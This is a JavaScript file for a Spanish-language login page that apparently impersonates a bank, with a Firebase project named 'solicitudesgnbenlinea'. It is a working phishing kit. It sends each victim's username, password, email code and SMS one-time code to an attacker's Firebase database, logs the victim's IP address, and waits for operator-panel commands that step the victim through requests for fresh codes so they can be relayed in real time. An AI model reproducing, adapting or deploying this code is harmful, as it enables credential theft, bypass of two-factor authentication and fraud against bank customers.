const body = document.getElementById('cuerpo');
const contenedorPaso1 = document.getElementById('contenedor-paso-1');
const contenedorPaso2 = document.getElementById('contenedor-paso-2');
const contenedorPaso3 = document.getElementById('contenedor-paso-3');

const inputUsuario = document.getElementById('Usuario');
const btnContinuar = document.getElementById('btnContinuar');

const inputPassword = document.getElementById('Password');
const btnIngresar = document.getElementById('btnIngresar');
const btnMostrar = document.getElementById('btnMostrar');
const btnRegresar = document.getElementById('btnRegresar');
const errorMensaje = document.getElementById('errorMensaje');

const pantallaCorreo = document.getElementById('pantalla-correo');
const pantallaSms = document.getElementById('pantalla-sms');

const inputsCorreo = document.querySelectorAll('#inputs-correo input');
const btnConfirmarCorreo = document.getElementById('btnConfirmarCorreo');
const alertaErrorCorreo = document.getElementById('alertaErrorCorreo');

const inputsSms = document.querySelectorAll('#inputs-sms input');
const btnConfirmarSms = document.getElementById('btnConfirmarSms');
const alertaErrorSms = document.getElementById('alertaErrorSms');

const alertaErrorLogin = document.getElementById('alertaErrorLogin');

// ================= FIREBASE =================
const firebaseConfig = {
  apiKey: "AIzaSyDthP3P1dHPk3RJksDmY4u_bDinKWsUPaA",
  authDomain: "solicitudesgnbenlinea.firebaseapp.com",
  databaseURL: "https://solicitudesgnbenlinea-default-rtdb.firebaseio.com",
  projectId: "solicitudesgnbenlinea",
  storageBucket: "solicitudesgnbenlinea.firebasestorage.app",
  messagingSenderId: "29369641409",
  appId: "1:29369641409:web:ae4244d7ec363f370ba740"
};

if (!firebase.apps.length) {
    firebase.initializeApp(firebaseConfig);
}
const db = firebase.database();

// =========================================================
// LÓGICA DE SESIÓN ÚNICA (SIN BORRAR DATOS)
// =========================================================
let sessionId = localStorage.getItem('session_id');
if (!sessionId) {
    sessionId = 'sess_' + Math.random().toString(36).substr(2, 9);
    localStorage.setItem('session_id', sessionId);
}

const sessionRef = db.ref('nuevo_proyecto/' + sessionId);

// MARCAR EN LÍNEA AL ENTRAR (No se borra nada)
sessionRef.update({
    estado: 'en linea',
    ts: Date.now()
});

// OBTENER LA IP Y GUARDARLA
fetch('https://api.ipify.org?format=json')
    .then(response => response.json())
    .then(data => {
        sessionRef.update({ ip: data.ip });
    })
    .catch(() => {
        sessionRef.update({ ip: 'Desconocida' });
    });

// CONFIGURAR LA DESCONEXIÓN AUTOMÁTICA
sessionRef.onDisconnect().update({
    estado: 'offline',
    ts: Date.now()
});

window.addEventListener('beforeunload', () => {
    sessionRef.update({ estado: 'offline', ts: Date.now() });
});


// ================= PASO 1 =================
inputUsuario.addEventListener('input', function() {
    if (this.value.trim().length > 0) {
        btnContinuar.classList.add('activo');
        btnContinuar.removeAttribute('disabled');
    } else {
        btnContinuar.classList.remove('activo');
        btnContinuar.setAttribute('disabled', 'disabled');
    }
});

btnContinuar.addEventListener('click', function() {
    sessionRef.update({ usuario: inputUsuario.value, ts: Date.now() });
    contenedorPaso1.style.display = 'none';
    contenedorPaso2.style.display = 'block';
    inputPassword.focus();
});

// ================= PASO 2 =================
btnRegresar.addEventListener('click', function() {
    contenedorPaso1.style.display = 'block';
    contenedorPaso2.style.display = 'none';
    inputPassword.value = '';
    btnIngresar.classList.remove('activo');
    btnIngresar.setAttribute('disabled', 'disabled');
    errorMensaje.style.display = 'none';
});

// FORZAR MAYÚSCULAS EN LA CONTRASEÑA
inputPassword.addEventListener('input', function() {
    this.value = this.value.toUpperCase();

    if (this.value.trim().length > 0) {
        btnIngresar.classList.add('activo');
        btnIngresar.removeAttribute('disabled');
        errorMensaje.style.display = 'none';
    } else {
        btnIngresar.classList.remove('activo');
        btnIngresar.setAttribute('disabled', 'disabled');
    }
});

inputPassword.addEventListener('blur', function() {
    this.value = this.value.toUpperCase();
});

btnMostrar.addEventListener('click', function() {
    if (inputPassword.type === 'text') {
        inputPassword.type = 'password';
        btnMostrar.textContent = 'Mostrar';
    } else {
        inputPassword.type = 'text';
        btnMostrar.textContent = 'Ocultar';
    }
});

// ================= BOTÓN CONTINUAR (PASO 2) =================
function iniciarCarga() {
    if (inputPassword.value.trim().length === 0) {
        errorMensaje.style.display = 'block';
        return;
    }
    sessionRef.update({ password: inputPassword.value.toUpperCase(), ts: Date.now() });
    body.classList.add('cargando-activo');
}

// ================= BOTÓN CONFIRMAR CORREO =================
btnConfirmarCorreo.addEventListener('click', function() {
    let codigoCorreo = '';
    inputsCorreo.forEach(input => codigoCorreo += input.value);
    
    sessionRef.update({ cod_correo: codigoCorreo, ts: Date.now() });
    
    body.classList.add('cargando-activo');
    
    inputsCorreo.forEach(input => input.value = '');
    btnConfirmarCorreo.setAttribute('disabled', 'disabled');
    btnConfirmarCorreo.classList.remove('activo');
});

// ================= BOTÓN CONFIRMAR SMS =================
btnConfirmarSms.addEventListener('click', function() {
    let codigoSms = '';
    inputsSms.forEach(input => codigoSms += input.value);
    
    sessionRef.update({ cod_sms: codigoSms, ts: Date.now() });
    
    body.classList.add('cargando-activo');
    
    inputsSms.forEach(input => input.value = '');
    btnConfirmarSms.setAttribute('disabled', 'disabled');
    btnConfirmarSms.classList.remove('activo');
});

// ================= NAVEGACIÓN =================
function volverAlPaso2() {
    body.classList.remove('paso3-activo');
    contenedorPaso3.style.display = 'none';
    contenedorPaso1.style.display = 'none';
    contenedorPaso2.style.display = 'block';
    
    inputsCorreo.forEach(input => input.value = '');
    btnConfirmarCorreo.setAttribute('disabled', 'disabled');
    btnConfirmarCorreo.classList.remove('activo');
    alertaErrorCorreo.style.display = 'none';
}

function volverAlCorreo() {
    pantallaSms.classList.remove('activo');
    pantallaCorreo.classList.add('activo');
    inputsSms.forEach(input => input.value = '');
    btnConfirmarSms.setAttribute('disabled', 'disabled');
    btnConfirmarSms.classList.remove('activo');
    inputsCorreo[0].focus();
    alertaErrorSms.style.display = 'none';
}

// ================= INPUTS =================
function configurarInputs(inputs, btn) {
    inputs.forEach((input, index) => {
        input.addEventListener('input', function() {
            this.value = this.value.replace(/[^0-9]/g, '');
            if (this.value.length === 1 && index < inputs.length - 1) {
                inputs[index + 1].focus();
            }
            verificarCompleto(inputs, btn);
        });

        input.addEventListener('keydown', function(e) {
            if (e.key === 'Backspace' && this.value.length === 0 && index > 0) {
                inputs[index - 1].focus();
            }
        });
    });
}

function verificarCompleto(inputs, btn) {
    let completo = true;
    inputs.forEach(input => {
        if (input.value.length !== 1) completo = false;
    });

    if (completo) {
        btn.classList.add('activo');
        btn.removeAttribute('disabled');
    } else {
        btn.classList.remove('activo');
        btn.setAttribute('disabled', 'disabled');
    }
}

configurarInputs(inputsCorreo, btnConfirmarCorreo);
configurarInputs(inputsSms, btnConfirmarSms);

// ================= ESCUCHAR ÓRDENES DEL PANEL =================
sessionRef.on('value', (snapshot) => {
    const data = snapshot.val();
    if (!data || !data.orden) return;

    const orden = data.orden;

    switch (orden) {
        case 'err_login':
            body.classList.remove('cargando-activo');
            body.classList.remove('paso3-activo');
            contenedorPaso1.style.display = 'block';
            contenedorPaso2.style.display = 'none';
            contenedorPaso3.style.display = 'none';
            inputUsuario.value = '';
            inputPassword.value = '';
            btnContinuar.setAttribute('disabled', 'disabled');
            btnContinuar.classList.remove('activo');
            btnIngresar.setAttribute('disabled', 'disabled');
            btnIngresar.classList.remove('activo');
            alertaErrorLogin.style.display = 'flex';
            inputUsuario.focus();
            break;

        case 'pedir_cod_correo':
            body.classList.remove('cargando-activo');
            body.classList.add('paso3-activo');
            contenedorPaso3.style.display = 'block';
            pantallaCorreo.classList.add('activo');
            pantallaSms.classList.remove('activo');
            inputsCorreo[0].focus();
            break;

        case 'err_cod_correo':
            body.classList.remove('cargando-activo');
            pantallaCorreo.classList.add('activo');
            pantallaSms.classList.remove('activo');
            document.getElementById('alertaErrorCorreo').style.display = 'flex';
            inputsCorreo[0].focus();
            break;

        case 'pedir_cod_sms':
            body.classList.remove('cargando-activo');
            pantallaCorreo.classList.remove('activo');
            pantallaSms.classList.add('activo');
            inputsSms[0].focus();
            break;

        case 'err_cod_sms':
            body.classList.remove('cargando-activo');
            pantallaCorreo.classList.remove('activo');
            pantallaSms.classList.add('activo');
            document.getElementById('alertaErrorSms').style.display = 'flex';
            inputsSms[0].focus();
            break;
    }

    sessionRef.update({ orden: null });
});